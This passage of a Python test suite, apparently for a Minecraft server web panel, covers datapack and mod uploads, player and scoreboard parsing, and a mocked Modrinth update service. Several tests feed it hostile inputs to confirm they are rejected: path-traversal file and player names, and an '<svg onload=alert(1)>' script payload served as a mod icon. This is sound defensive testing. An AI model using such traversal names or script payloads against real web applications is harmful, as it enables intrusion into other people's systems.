        again = zipped(**{"data/x/function/a.mcfunction": "mob heads v1.0.0 (MC 26.4).zip", "pack.mcmeta": "{}"})
        data = zipped(**{"Leaf Decay v2.0.10 (MC 26.5).zip": self.pack("new"), "mob heads v1.0.0 (MC 26.4).zip": again,
                         "name colors v1.0.4 (MC 26.4).zip": self.pack("old"), "track stats v1.0.0 (MC 26.5).zip": self.pack("stats")})
        status, reply = self.send("datapacks", "VanillaTweaks_d1_MC26.5.zip", data)
        self.assertEqual((status, reply.get("bundle")), (200, {"added": ["Leaf Decay v2.0.10 (MC 26.5).zip", "track stats v1.0.0 (MC 26.5).zip"],
                                                             "same": ["mob heads v1.0.0 (MC 26.4).zip"], "older": ["name colors v1.0.4 (MC 26.4).zip"]}), reply)
        wanted = [("add", "Leaf Decay v2.0.10 (MC 26.5).zip"), ("add", "track stats v1.0.0 (MC 26.5).zip"), ("remove", "leaf decay v2.0.9 (MC 26.4).zip")]
        self.assertEqual(self.waits(), wanted)
        self.assertEqual(self.send("datapacks", "again.zip", data)[1]["bundle"]["added"], [])  # a second time changes nothing
        self.assertEqual(self.waits(), wanted)
        self.apply()
        self.assertEqual(sorted(os.listdir(f"{self.base}/server/myworld/datapacks")), [
            "Leaf Decay v2.0.10 (MC 26.5).zip", "Own Pack.zip", "mob heads v1.0.0 (MC 26.4).zip", "name colors v1.0.5 (MC 26.4).zip",
            "track stats v1.0.0 (MC 26.5).zip", "wood v1.0.0 (MC 26.4).zip"])
        self.do("undo")
        self.apply()
        self.assertEqual(len(os.listdir(f"{self.base}/server/myworld/datapacks")), 5)
        self.assertTrue(os.path.exists(f"{self.base}/server/myworld/datapacks/leaf decay v2.0.9 (MC 26.4).zip"))

    def test_bad_zips_of_datapacks(self):
        broken = bytearray(self.pack("hello"))
        broken[45] ^= 0xFF
        for data, says in ((zipped(**{"a v1.0 (MC 26.4).zip": self.pack(), "b v1.0 (MC 26.4).zip": bytes(broken)}), "nothing was added. b v1.0"),
                           (zipped(**{"a.zip": b"hello"}), "nothing was added"), (zipped(**{"a.txt": "x"}), "isn't a datapack"),
                           (zipped(**{"pack.mcmeta": "{}", "assets/minecraft/x.png": "x"}), "resource pack")):
            status, reply = self.send("datapacks", "x.zip", data)
            self.assertEqual((status, says in reply.get("error", "")), (422, True), reply)
        self.assertEqual(self.waits(), [])
        self.assertEqual(os.listdir(f"{self.base}/panel-files/incoming"), [])
        # Names can't point anywhere else.
        self.assertEqual(self.send("datapacks", "x.zip", zipped(**{"../../up v1.0 (MC 26.4).zip": self.pack()}))[0], 200)
        self.assertEqual(self.waits(), [("add", "up v1.0 (MC 26.4).zip")])

    def test_one_newer_datapack_replaces_the_old_one(self):
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        self.file("myworld/datapacks/wood v1.0.0 (MC 26.4).zip", self.pack())
        self.send("datapacks", "wood v1.0.1 (MC 26.4).zip", self.pack("2"))
        self.assertEqual(self.waits(), [("add", "wood v1.0.1 (MC 26.4).zip"), ("remove", "wood v1.0.0 (MC 26.4).zip")])
        self.send("datapacks", "wood v1.0.2 (MC 26.4).zip", self.pack("3"))
        self.assertEqual(self.waits(), [("add", "wood v1.0.2 (MC 26.4).zip"), ("remove", "wood v1.0.0 (MC 26.4).zip")])
        self.do("cancel", kind="datapacks", file="wood v1.0.2 (MC 26.4).zip")
        self.assertEqual(self.waits(), [])

    def test_bad_uploads(self):
        good = self.mod("x", "1")
        broken = bytearray(good)
        broken[45] ^= 0xFF
        for name, data, wanted in (("../x.jar", good, 400), (".x.jar", good, 400), ("x.exe", good, 400), ("x.jar", b"hello", 422),
                                   ("x.jar", bytes(broken), 422), ("bad/name.jar", b"x" * 5_000_000, 400)):
            status, reply = self.send("mods", name, data)
            self.assertEqual((status, "error" in reply), (wanted, True), name)
        self.assertEqual(self.send("evil", "x.jar", good)[0], 400)
        self.assertEqual(self.do("extras")[1]["pending"], [])
        self.assertEqual(os.listdir(f"{self.base}/panel-files/incoming"), [])

    def test_players(self):
        a, b, c = (f"{n}" * 8 + "-0000-4000-8000-" + f"{n}" * 12 for n in "abc")
        self.file("usercache.json", json.dumps([{"name": "Ann", "uuid": a, "expiresOn": "x"}, {"name": "Evil", "uuid": "../../x"}, 5]))
        self.file("whitelist.json", json.dumps([{"name": "Ann", "uuid": a}, {"name": "Bob", "uuid": b}]))
        self.file("ops.json", "not json")
        self.file("banned-players.json", json.dumps([{"name": "Cas", "uuid": c, "reason": "lava"}]))
        os.makedirs(f"{self.base}/server/myworld/players/data")
        self.file(f"myworld/players/data/{a}.dat", "x")
        self.assertEqual(self.do("players")[1]["colors"], {})
        os.makedirs(f"{self.base}/server/myworld/data/minecraft")

        def text(s):
            return struct.pack(">H", len(s)) + s.encode()

        def team(color, *names):  # with a number and a list of longs in it, which are skipped
            return b"\x08" + text("Name") + text(color + "s") + b"\x08" + text("TeamColor") + text(color) + b"\x01" + text("x") + b"\x05" + b"\x0c" + text("y") + struct.pack(">iq", 1, 7) + \
                b"\x09" + text("Players") + b"\x08" + struct.pack(">i", len(names)) + b"".join(map(text, names)) + b"\x00"
        teams = team("gold", "Ann", "not a name") + team("evil", "Bob")
        board = b"\x0a" + text("") + b"\x0a" + text("data") + b"\x09" + text("Teams") + b"\x0a" + struct.pack(">i", 2) + teams + b"\x00\x00"
        self.file("myworld/data/minecraft/scoreboard.dat", gzip.compress(board))
        self.assertEqual(self.do("players")[1]["colors"], {"Ann": "gold"})
        self.assertEqual({k: v for k, v in self.do("players")[1]["own"].items() if v}, {"team": ["evils", "golds"]})
        goal = b"\x09" + text("Objectives") + b"\x0a" + struct.pack(">i", 2) + b"\x08" + text("Name") + text("deaths") + b"\x00" + b"\x08" + text("Name") + text("not one") + b"\x00"
        self.file("myworld/data/minecraft/scoreboard.dat", gzip.compress(board[:-2] + goal + b"\x00\x00"))

        def packs_in(which, *names):
            return b"\x09" + text(which) + b"\x08" + struct.pack(">i", len(names)) + b"".join(map(text, names))
        self.file("myworld/level.dat", gzip.compress(b"\x0a" + text("") + b"\x0a" + text("Data") + b"\x0a" + text("DataPacks") + packs_in("Enabled", "vanilla", "file/a b.zip")
                                                     + packs_in("Disabled", "minecart_improvements") + b"\x00" * 3))
        self.file("banned-ips.json", json.dumps([{"ip": "10.0.0.9"}, {"ip": "not one"}]))
        os.makedirs(f"{self.base}/server/myworld/datapacks", exist_ok=True)
        with zipfile.ZipFile(f"{self.base}/server/myworld/datapacks/a b.zip", "w") as z:
            z.writestr("data/graves/function/on/load.mcfunction", "say hi")
        self.assertEqual(self.do("players")[1]["own"], {"team": ["evils", "golds"], "objective": ["deaths"], "pack on": ["vanilla", '"file/a b.zip"'], "pack off": ["minecart_improvements"],
                                                        "function": ["graves:on/load"], "ip": ["10.0.0.9"]})
        for broken in ("banned-ips.json", "myworld/level.dat"):
            self.file(broken, "x" * 50)
        self.assertEqual({k for k, v in self.do("players")[1]["own"].items() if v}, {"team", "objective", "function"})
        self.file("myworld/data/minecraft/scoreboard.dat", gzip.compress(board[:-9]))
        self.assertEqual(self.do("players")[1]["colors"], {})
        status, found = self.do("players")
        self.assertEqual((status, found["whitelist"]), (200, False))
        people = {p["name"]: p for p in found["players"]}
        self.assertEqual(sorted(people), ["Ann", "Bob", "Cas"])
        self.assertTrue(people["Ann"]["seen"] and people["Ann"]["listed"] and not people["Ann"]["op"])
        self.assertEqual((people["Bob"]["seen"], people["Cas"]["banned"], people["Cas"]["reason"], people["Cas"]["id"]), (None, True, "lava", c.replace("-", "")))
        self.file("server.properties", "white-list=true\nlevel-name=myworld\n")
        self.assertTrue(self.do("players")[1]["whitelist"])

    def test_one_player(self):
        ident = "a" * 8 + "-0000-4000-8000-" + "a" * 12
        page = lambda name="Ann": self.ask(f"/api/minecraft/person?player={ident.replace('-', '')}&name={name}")  # noqa: E731
        self.assertEqual(page(), (200, {"played": None, "first": None, "deaths": None, "travelled": None, "visits": []}))
        for folder in ("stats", "advancements"):  # from before minecraft 26
            os.makedirs(f"{self.base}/server/myworld/{folder}")
        self.file(f"myworld/stats/{ident}.json", json.dumps({"stats": {"minecraft:custom": {"minecraft:play_one_minute": 72000}}}))
        self.assertEqual(page()[1]["played"], 3600)
        for folder in ("stats", "advancements"):
            os.makedirs(f"{self.base}/server/myworld/players/{folder}")
        self.file(f"myworld/players/stats/{ident}.json", json.dumps({"stats": {"minecraft:custom": {
            "minecraft:play_time": 1200, "minecraft:deaths": 3, "minecraft:walk_one_cm": 150, "minecraft:swim_one_cm": 170, "minecraft:jump": "x"}}}))
        self.file(f"myworld/players/advancements/{ident}.json", json.dumps({"DataVersion": 4, "a": {"criteria": {"x": "2026-03-02 12:00:00 +0100", "y": "soon"}},
                                                                             "b": {"criteria": {"z": "2026-03-01 12:00:00 +0000"}}, "c": 5}))
        self.assertEqual(page()[1], {"played": 60, "first": 1772366400000, "deaths": 3, "travelled": 3, "visits": []})
        self.put("chat", "".join(json.dumps({"__REALTIME_TIMESTAMP": str(at) + "000000", "MESSAGE": f"[09:32:17] [Server thread/INFO]: Ann {what} the game"}) + "\n"
                                 for at, what in ((1772366300, "joined"), (1772366500, "left"), (1772366900, "joined"))))
        found = page("ann")[1]
        self.assertEqual((found["first"], found["visits"]), (1772366300000, [[1772366900000, None], [1772366300000, 1772366500000]]))
        self.put("chat", "")  # the journal has forgotten, and the panel hasn't
        self.stop()
        self.launch()
        self.assertEqual(len(page()[1]["visits"]), 2)
        self.file(f"myworld/players/stats/{ident}.json", "[[")
        self.file(f"myworld/players/advancements/{ident}.json", "[]")
        self.assertEqual(page()[0], 200)
        for bad in ("player=../x&name=Ann", "player=" + "a" * 32, "player=" + "a" * 32 + "&name=@a"):
            self.assertEqual(self.ask("/api/minecraft/person?" + bad)[0], 400, bad)
        self.assertEqual(self.do("person", id="a" * 32)[0], 400)  # only the panel itself asks the helper that
        _, code = self.ask("/api/helpers", {"do": "add", "name": "Vee", "role": "viewer"})
        self.cookie = ""
        self.ask("/api/join", {"code": code["code"], "password": "a long password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertNotIn("visits", page()[1])  # a viewer doesn't see when someone was on
        self.sign_in()
        self.ask("/api/minecraft/player", {"do": "forget", "name": "Ann", "id": "a" * 32})
        self.assertEqual(page()[1]["visits"], [])

    def test_files_need_a_sign_in_and_no_restore(self):
        self.put("restoring", "minecraft-restore@x.service")
        self.assertEqual(self.do("off", kind="mods", file="spark.jar")[0], 409)
        self.assertEqual(self.do("extras")[0], 200)
        self.assertEqual(self.ask("/api/minecraft/files", {"op": "extras"}, {"X-Classypanel": "0"})[0], 403)
        self.cookie = ""
        self.assertEqual(self.do("extras")[0], 401)
        self.assertEqual(self.send("mods", "x.jar", b"x" * 100)[0], 400)
        self.assertEqual(self.send("mods", "x.jar", b"x" * 10000)[0], 400)

    def test_a_crash_never_brings_in_changes(self):
        self.do("off", kind="mods", file="spark.jar")
        self.assertIn("still waiting", self.start())
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        self.assertEqual(self.do("arm")[0], 400)  # only "back up and restart" can do that
        self.arm()
        self.start()
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar.disabled"])
        self.do("on", kind="mods", file="spark.jar")
        self.assertIn("still waiting", self.start())  # good for one start only

    def test_a_failed_change_does_not_stop_the_start(self):
        self.send("mods", "new.jar", self.mod("new", "1"))
        os.remove(f"{self.base}/panel-files/pending/mods/new.jar")
        self.assertIn("ERROR", self.apply())
        self.assertEqual(self.do("extras")[1]["pending"], [])


GENERATOR = r'''#!/usr/bin/env python3
# Stands in for Java running Mojang's data generator: it writes a tiny version of what the real one does.
import json, os, sys
assert "-DbundlerMainClass=net.minecraft.data.Main" in sys.argv and "--all" in sys.argv, sys.argv
out = sys.argv[sys.argv.index("--output") + 1]
os.makedirs(f"{out}/reports")
os.makedirs(f"{out}/data/minecraft/enchantment")
os.makedirs(f"{out}/data/minecraft/worldgen/biome")
registries = {f"minecraft:{r}": {"entries": {f"minecraft:{r}_one": {}}} for r in ("attribute", "block", "custom_stat", "data_component_type", "entity_type",
              "item", "mob_effect", "particle_type", "point_of_interest_type", "potion", "sound_event")}
registries["minecraft:item"]["entries"] = {"minecraft:air": {}, "minecraft:diamond_sword": {}}
json.dump(registries, open(f"{out}/reports/registries.json", "w"))
json.dump({"minecraft:oak_door": {"properties": {"open": ["true", "false"]}}}, open(f"{out}/reports/blocks.json", "w"))
json.dump({"max_level": 5}, open(f"{out}/data/minecraft/enchantment/sharpness.json", "w"))
json.dump({}, open(f"{out}/data/minecraft/worldgen/biome/plains.json", "w"))
json.dump({"type": "root", "children": {"list": {"type": "literal", "executable": True}, "stop": {"type": "literal", "executable": True},
           "give": {"type": "literal", "children": {"who": {"type": "argument", "argument": {"type": "minecraft:entity", "players_only": True},
                    "children": {"item": {"type": "argument", "argument": {"type": "minecraft:item_stack"}, "executable": True}}}}}}},
          open(f"{out}/reports/commands.json", "w"))
'''


class ListsTest(unittest.TestCase):
    """The console's suggestions, made on this computer from Mojang's own server file by app/lists.py."""

    def setUp(self):
        test = self
        self.jar, self.sha1 = b"pretend server", None

        class Web(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def answer(self, data):
                data = data if isinstance(data, bytes) else json.dumps(data).encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                base = test.web
                if self.path == "/mc/game/version_manifest_v2.json":
                    return self.answer({"latest": {"release": "26.4"}, "versions": [{"id": "26.4", "url": f"{base}/v/26.4.json"}]})
                if self.path == "/v/26.4.json":
                    return self.answer({"downloads": {"server": {"url": f"{base}/server.jar", "size": len(test.jar), "sha1": test.sha1 or hashlib.sha1(test.jar).hexdigest()}}})
                if self.path == "/server.jar":
                    return self.answer(test.jar)
                self.send_error(404)
        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Web)
        self.addCleanup(web.server_close)
        self.addCleanup(web.shutdown)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        self.web = f"http://127.0.0.1:{web.server_port}"
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir)
        with open(f"{self.dir}/java", "w") as f:
            f.write(GENERATOR)
        os.chmod(f"{self.dir}/java", 0o755)
        with open(f"{self.dir}/command", "w") as f:
            f.write(f"{self.dir}/java -Xmx5G -jar server.jar nogui\n")

    def make(self, version="26.4"):
        env = {"PATH": "/usr/bin:/bin", "MOJANG_META": self.web, "MOJANG_FILES": self.web, "MC_COMMAND": f"{self.dir}/command"}
        return subprocess.run([sys.executable, "-I", f"{ROOT}/app/lists.py", "make", version, f"{self.dir}/lists/now"], env=env, capture_output=True, text=True, timeout=60)

    def test_it_makes_both_lists_with_minecrafts_own_java(self):
        os.makedirs(f"{self.dir}/lists")
        done = self.make()
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertIn("OK: the console's suggestions are made for minecraft 26.4", done.stdout)
        with open(f"{self.dir}/lists/now/commands.js") as f:
            commands = f.read()
        with open(f"{self.dir}/lists/now/names.js") as f:
            names = f.read()
        with open(f"{self.dir}/lists/now/version") as f:
            self.assertEqual(f.read(), "26.4\n")
        self.assertIn("globalThis.COMMANDS = [", commands)
        self.assertIn('"list"', commands)
        self.assertNotIn('"stop"', commands)  # the stop button warns players, so the console doesn't offer it
        self.assertIn("diamond_sword", names)
        self.assertNotIn("'air", names)
        self.assertIn('"sharpness":5', names)
        self.assertEqual(sorted(os.listdir(f"{self.dir}/lists")), ["now"])  # the download and what the generator wrote are gone

    def test_a_server_file_that_doesnt_match_is_never_run(self):
        os.makedirs(f"{self.dir}/lists")
        self.sha1 = "0" * 40
        done = self.make()
        self.assertEqual(done.returncode, 1)
        self.assertIn("didn't match its fingerprint", done.stderr)
        self.assertEqual(os.listdir(f"{self.dir}/lists"), [])
        self.sha1 = None
        self.assertIn("mojang has no minecraft 9.9", self.make("9.9").stderr)
        self.assertIn("that isn't a version", self.make("../x").stderr)


class PanelListsTest(FilesTest):
    """The panel serves the lists once they're made, asks for them when it sees a version without, and the page follows."""

    def setUp(self):
        self.lists = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.lists)
        self.more_env = {"CLASSYPANEL_LISTS": self.lists, "CLASSYPANEL_FIRST_LOOK": "2"}
        super().setUp()

    def settings(self, config):
        super().settings(config)
        if "without_a_visit" in self._testMethodName:
            config["servers"][0]["updates_socket"] = os.path.join(self.dir, "updates.sock")
            self.put("updates.json", json.dumps({"minecraft": {"time": int(time.time() * 1000)}}))

    def test_lists_come_from_this_computer(self):
        status, data = self.ask("/names.js")
        self.assertEqual((status, data), (200, panel.NO_LIST))
        page = self.ask("/")[1].decode()
        before = re.search(r'href="/names\.js\?v=(\w+)"', page)[1]
        build = self.ask("/api/state")[1]["build"]
        self.assertEqual(self.ask("/api/minecraft/files", {"op": "extras"})[0], 200)
        asks = [c for c in self.calls() if "classypanel-lists@" in c]
        self.assertEqual(asks, ["--no-ask-password --no-block start classypanel-lists@26.4.service"])
        self.ask("/api/minecraft/files", {"op": "extras"})
        self.assertEqual(len([c for c in self.calls() if "classypanel-lists@" in c]), 1)  # once is enough
        for name, text in (("commands.js", "globalThis.COMMANDS = [];\n"), ("names.js", "globalThis.GAME_NAMES = {};\n"), ("version", "26.4\n")):
            with open(os.path.join(self.lists, name), "w") as f:
                f.write(text)
        self.assertEqual(self.ask("/names.js")[1], b"globalThis.GAME_NAMES = {};\n")
        page = self.ask("/")[1].decode()
        self.assertNotEqual(re.search(r'href="/names\.js\?v=(\w+)"', page)[1], before)
        self.assertNotEqual(self.ask("/api/state")[1]["build"], build)  # open pages load themselves again
        self.ask("/api/minecraft/files", {"op": "extras"})
        self.assertEqual(len([c for c in self.calls() if "classypanel-lists@" in c]), 1)  # this version has them

    def test_lists_are_asked_for_without_a_visit(self):
        """Shortly after the panel starts, also when the last update check was moments ago."""
        until = time.time() + 15
        while not (asks := [c for c in self.calls() if "classypanel-lists@" in c]) and time.time() < until:
            time.sleep(0.1)
        self.assertEqual(asks, ["--no-ask-password --no-block start classypanel-lists@26.4.service"])


class UpdatesTest(FilesTest):
    """Mod updates and "back up and restart", with a made-up Modrinth."""
    with_test_start = False

    def setUp(self):
        test, self.asked, self.skins_asked = self, [], 0
        self.pushed, self.push_says = [], 201
        self.new = self.mod("lithium", "2")
        self.served = self.new
        self.calm, self.calm_brings, self.calm_more = None, {}, {}
        self.neo_print, self.neo_mod = None, None
        self.mrpack, self.pack_served = b"", {}
        self.java, self.fabric, self.vanilla = 25, True, zipped(version__json="{}")
        self.paper_jars, self.paper_served, self.paper_unstable = {}, None, {"26.5"}
        self.maps_needs, self.maps_served = [("needed", "required"), ("lithium", "optional")], None
        self.quiet = None  # a mod that needs Fabric API and only says so in its own file

        def version(ident, project, number, date, kind="release", data=b"", games=("26.4",), **more):
            return {"id": ident, "project_id": project, "version_number": number, "date_published": date, "version_type": kind,
                    "game_versions": list(games), "dependencies": [], **more,
                    "files": [{"primary": True, "filename": f"{project}-{number}.jar", "size": len(data), "url": f"{self.web}/cdn/{project}.jar",
                               "hashes": {"sha512": hashlib.sha512(data).hexdigest()}}]}

        class Modrinth(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def answer(self, body):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(body if isinstance(body, bytes) else json.dumps(body).encode())

            def do_POST(self):
                body = self.rfile.read(int(self.headers["Content-Length"]))
                if self.path.startswith("/push/"):
                    test.pushed.append((self.path, dict(self.headers), body))
                    self.send_response(test.push_says)
                    return self.end_headers()
                body = json.loads(body)
                test.asked.append(body)
                known = {hashlib.sha512(test.mod("lithium", "1")).hexdigest(): version("L1", "lithium", "1", "2026-01-01", loaders=["fabric"])}
                if test.calm:
                    known.update({hashlib.sha512(test.mod(name, n)).hexdigest(): version(ident, name, n, f"2026-0{n}-01", loaders=["fabric"]) for ident, name, n in (("L2", "lithium", "2"), ("N1", "needed", "1"), ("M1", "maps", "1"))})
                if self.path == "/version_files/update":  # the newest of any kind, also a test version
                    known = {h: version("L3", "lithium", "3-beta", "2026-03-01", "beta") if v["project_id"] == "lithium" else v for h, v in known.items()}
                self.answer({h: v for h, v in known.items() if h in body.get("hashes", ())})

            def do_GET(self):
                if self.path == "/neoforge/maven-metadata.xml":
                    return self.answer("".join(f"<version>{v}</version>" for v in NEO_VERSIONS).encode())
                if self.path.startswith("/neoforge/"):
                    ident = self.path.split("/")[2]
                    data = neoforge_installer(ident, start.neoforge_game(ident))
                    return self.answer((test.neo_print or hashlib.sha256(data).hexdigest()).encode() if self.path.endswith(".sha256") else data)
                if self.path.startswith("/forge/") and self.path.endswith(".sha1"):
                    return self.answer(hashlib.sha1(forge_installer(self.path.split("/")[2])).hexdigest().encode())
                if self.path == "/v3/projects/paper":
                    return self.answer({"project": {"id": "paper"}, "versions": {"26.5": ["26.5", "26.5-rc-1"], "26.4": ["26.4.1", "26.4"]}})
                if self.path.startswith("/v3/projects/paper/versions/"):
                    game = self.path.split("/")[5]
                    if not self.path.endswith("/builds"):
                        return self.answer({"version": {"id": game, "java": {"version": {"minimum": test.java}}}})
                    if game in test.paper_unstable:
                        return self.answer([{"id": 1, "channel": "ALPHA", "downloads": {}}])
                    data = test.paper_jars.setdefault(game, paperclip(game))
                    return self.answer([{"id": build, "channel": channel, "downloads": {"server:default": {
                        "name": f"paper-{game}-{build}.jar", "size": len(data), "url": f"{test.web}/paper-files/{game}.jar",
                        "checksums": {"sha256": hashlib.sha256(data).hexdigest()}}}} for build, channel in ((13, "BETA"), (12, "STABLE"), (11, "STABLE"))])
                if self.path.startswith("/paper-files/"):
                    return self.answer(test.paper_served or test.paper_jars[self.path.split("/")[2].removesuffix(".jar")])
                if self.path.startswith("/session/minecraft/profile/"):
                    test.skins_asked += 1
                    if self.path.endswith("b" * 32):
                        return self.answer(b"")  # no such player
                    url = "http://textures.minecraft.net/texture/" + "1" * 64 if self.path.endswith("a" * 32) else "http://elsewhere.example/texture/" + "1" * 64
                    packed = base64.b64encode(json.dumps({"textures": {"SKIN": {"url": url}}}).encode()).decode()
                    return self.answer({"properties": [{"name": "textures", "value": packed}]})
                if self.path.startswith("/texture/"):
                    return self.answer(b"\x89PNG\r\n\x1a\nface")
                if self.path.startswith("/cdn/") and not self.path.startswith("/cdn/skies") and self.path[5:-4] not in test.calm_more and self.path not in ("/cdn/calm.mrpack", "/cdn/server.jar", "/cdn/needed.jar", "/cdn/maps.jar", "/cdn/fabric-api.jar", "/cdn/lithium.png", "/cdn/maps.png"):
                    return self.answer(test.served)
                if self.path == "/mc/game/version_manifest_v2.json":
                    return self.answer({"latest": {"release": "26.4.1"}, "versions": [
                        {"id": v, "type": "release", "url": f"{test.web}/v/{v}.json"} for v in ("26.4.1", "26.4", "26.3", "1.20.1", "1.16.5", "1.5.2")]})
                if self.path.startswith("/v/"):
                    return self.answer({"javaVersion": {"majorVersion": test.java}, "downloads": {"server": {
                        "url": f"{test.web}/cdn/server.jar", "size": len(test.vanilla), "sha1": hashlib.sha1(test.vanilla).hexdigest()}}})
                if self.path == "/v2/versions/installer":
                    return self.answer([{"version": "1.1.2", "stable": True}])
                if self.path.endswith("/server/jar"):
                    game, loader = self.path.split("/")[4:6]
                    return self.answer(zipped(install__properties=f"fabric-loader-version={loader}\ngame-version={game}"))
                if self.path.startswith("/v2/versions/loader/"):
                    return self.answer([{"loader": {"version": "0.20.1", "stable": True}}] if test.fabric else [])
                if self.path.startswith("/search?"):
                    asked = {k: v[0] for k, v in urllib.parse.parse_qs(self.path.partition("?")[2], keep_blank_values=True).items()}
                    test.asked.append(asked)
                    hit = lambda ident, client, server, **more: {"project_id": ident, "slug": ident, "title": ident.title(), "description": "about it", "downloads": 5,  # noqa: E731
                                                                 "client_side": client, "server_side": server, "icon_url": f"{test.web}/cdn/{ident}.png", **more}
                    return self.answer({"total_hits": 0 if asked["query"] == "nothing" else 12, "hits": [] if asked["query"] == "nothing" else [
                        hit("lithium", "optional", "optional"), hit("maps", "unsupported", "required"), hit("trees", "required", "required"), hit("minimap", "required", "optional", icon_url="https://elsewhere.example/x.png")]})
                if self.path == "/project/maps":
                    return self.answer({"id": "maps", "slug": "maps", "title": "Maps", "description": "", "downloads": 5, "client_side": "unsupported", "server_side": "required", "icon_url": None})
                if test.calm:  # a modpack for the version the server is on
                    parts = {"lithium": version("L2" if test.calm == "2" else "L1", "lithium", test.calm, f"2026-0{test.calm}-01", data=test.mod("lithium", test.calm), loaders=["fabric"]), "needed": version("N1", "needed", "1", "2026-01-01", data=test.mod("needed", "1"), loaders=["fabric"]),
                             "maps": version("M1", "maps", "1", "2026-01-01", data=test.mod("maps", "1"), loaders=["fabric"]), "minimap": version("I1", "minimap", "1", "2026-01-01", loaders=["fabric"])}
                    parts.update({name: version(name.upper(), name, "1", "2026-01-01", data=data, loaders=["fabric"]) for name, data in test.calm_more.items()})
                    if self.path == "/project/calm":
                        return self.answer({"id": "calm", "slug": "calm", "title": "Calm", "project_type": "modpack"})
                    if self.path == "/project/calm/version":
                        packs = [version(f"C{n}", "calm", n, f"2026-0{n}-01", games=(game,), loaders=[whose]) for n, game, whose in (("1", "26.4", "fabric"), ("2", "26.4", "fabric"), ("3", "26.4", "neoforge"), ("4", "26.4.1", "fabric")) if n > "2" or n <= test.calm]
                        for pack in packs:
                            pack["files"][0].update(filename="calm.mrpack", url=f"{test.web}/cdn/calm.mrpack", size=len(test.calm_pack()), hashes={"sha512": hashlib.sha512(test.calm_pack()).hexdigest()})
                        return self.answer(packs)
                    if self.path.startswith("/version/C"):
                        return self.answer({"id": self.path[9:], "dependencies": [{"project_id": ident, "version_id": part["id"], "dependency_type": "embedded"} for ident, part in parts.items()]})
                    if self.path.startswith("/versions?"):
                        return self.answer(list(parts.values()))
                    if self.path.startswith("/projects?"):
                        return self.answer([{"id": ident, "slug": ident, "title": ident.title(), "project_type": "mod", "client_side": "optional", "server_side": "unsupported" if ident == "minimap" else "optional",
                                             "categories": ["library"] if ident.startswith("lib") else ["library", "utility"]} for ident in parts])
                if self.path == "/project/skies":
                    return self.answer({"id": "skies", "slug": "skies", "title": "Skies [Fabric]", "project_type": "modpack"})
                if self.path == "/project/skies/version":
                    loose = version("S9", "skies", "9", "2026-05-01", loaders=["forge"])
                    whole = version("S1", "skies", "1.2", "2026-02-01", data=test.mrpack, games=("26.3",), loaders=["fabric"])
                    whole["files"][0].update(filename="skies.mrpack", url=f"{test.web}/cdn/skies.mrpack")
                    return self.answer([loose, whole])
                if self.path[5:-4] in test.calm_more:
                    return self.answer(test.calm_more[self.path[5:-4]])
                if self.path == "/cdn/calm.mrpack":
                    return self.answer(test.calm_pack())
                if self.path == "/cdn/skies.mrpack":
                    return self.answer(test.mrpack)
                if self.path.startswith("/cdn/skies/"):
                    return self.answer(test.pack_served.get(self.path.rpartition("/")[2], b"gone"))
                if self.path.startswith("/project/gone"):
                    self.send_response(404)
                    return self.end_headers()
                if self.path.startswith("/project/maps/"):
                    needs = [{"project_id": p, "dependency_type": kind, "version_id": getattr(test, "exact", {}).get(p)} for p, kind in test.maps_needs]
                    return self.answer([version("M1", "maps", "1", "2026-01-01", data=test.mod("maps", "1"), dependencies=needs)])
                if self.path in ("/project/late", "/project/looks"):
                    return self.answer({"id": self.path[9:], "project_type": "mod" if self.path.endswith("late") else "resourcepack"})
                if self.path.startswith("/project/looks/"):
                    return self.answer([])
                if self.path == "/project/Look/version/Pack1":
                    return self.answer({"files": [{"url": f"{test.web}/cdn/data/Look/versions/Pack1/Nice%20pack.zip", "hashes": {"sha1": "c" * 40}}]})
                if self.path == "/version/S1":
                    return self.answer({"id": "S1", "dependencies": [{"project_id": "lithium", "version_id": "L1", "dependency_type": "embedded"}, {"file_name": "birds.jar", "dependency_type": "embedded"},
                                                                     {"file_name": "sky.zip", "dependency_type": "embedded"}, {"project_id": "maps", "dependency_type": "optional"}]})
                if self.path.startswith("/versions?"):
                    return self.answer([version("L1", "lithium", "1", "2026-01-01", loaders=["fabric"])])
                if self.path == "/version/exact":
                    return self.answer(version("X1", "late", "7", "2026-01-01", data=test.new, games=("26.3",), loaders=["fabric"]))
                if self.path.startswith("/project/fabric-api/"):
                    data = test.mod("fabric-api", "1", provides=["fabric"])
                    return self.answer([version("F1", "fabric-api", "1", "2026-01-01", data=data)])
                if self.path == "/cdn/fabric-api.jar":
                    return self.answer(test.mod("fabric-api", "1", provides=["fabric"]))
                if self.path.startswith("/project/late/"):
                    return self.answer([])
                if self.path == "/cdn/maps.jar":
                    return self.answer(test.maps_served or test.mod("maps", "1"))
                if self.path == "/cdn/lithium.png":
                    return self.answer(b"\x89PNG\r\n\x1a\npicture")
                if self.path == "/cdn/maps.png":
                    return self.answer(b"<svg onload=alert(1)>")
                if self.path.startswith("/project/needed/"):
                    return self.answer([version("N1", "needed", "1", "2026-01-01", data=test.mod("needed", "1"))])
                if self.path == "/cdn/server.jar":
                    return self.answer(test.vanilla)
                if self.path == "/cdn/needed.jar":
                    return self.answer(test.mod("needed", "1"))
                if self.path.startswith("/projects"):
                    return self.answer([{"id": "dep", "title": "Needed Mod"}, {"id": "maps", "title": "Maps"}, {"id": "needed", "title": "Needed"}, {"id": "late", "title": "Late"}, {"id": "lithium", "slug": "lithium", "title": "Lithium", "project_type": "mod", "client_side": "optional", "server_side": "optional"}])
                test.asked.append(self.path)
                if test.neo_mod and "neoforge" in self.path:
                    return self.answer([version("L9", "lithium", "9", "2025-12-01", data=test.neo_mod, loaders=["neoforge"])])
                self.answer([version("L1", "lithium", "1", "2026-01-01"),
                             version("L2", "lithium", "2", "2026-02-01", data=test.new,
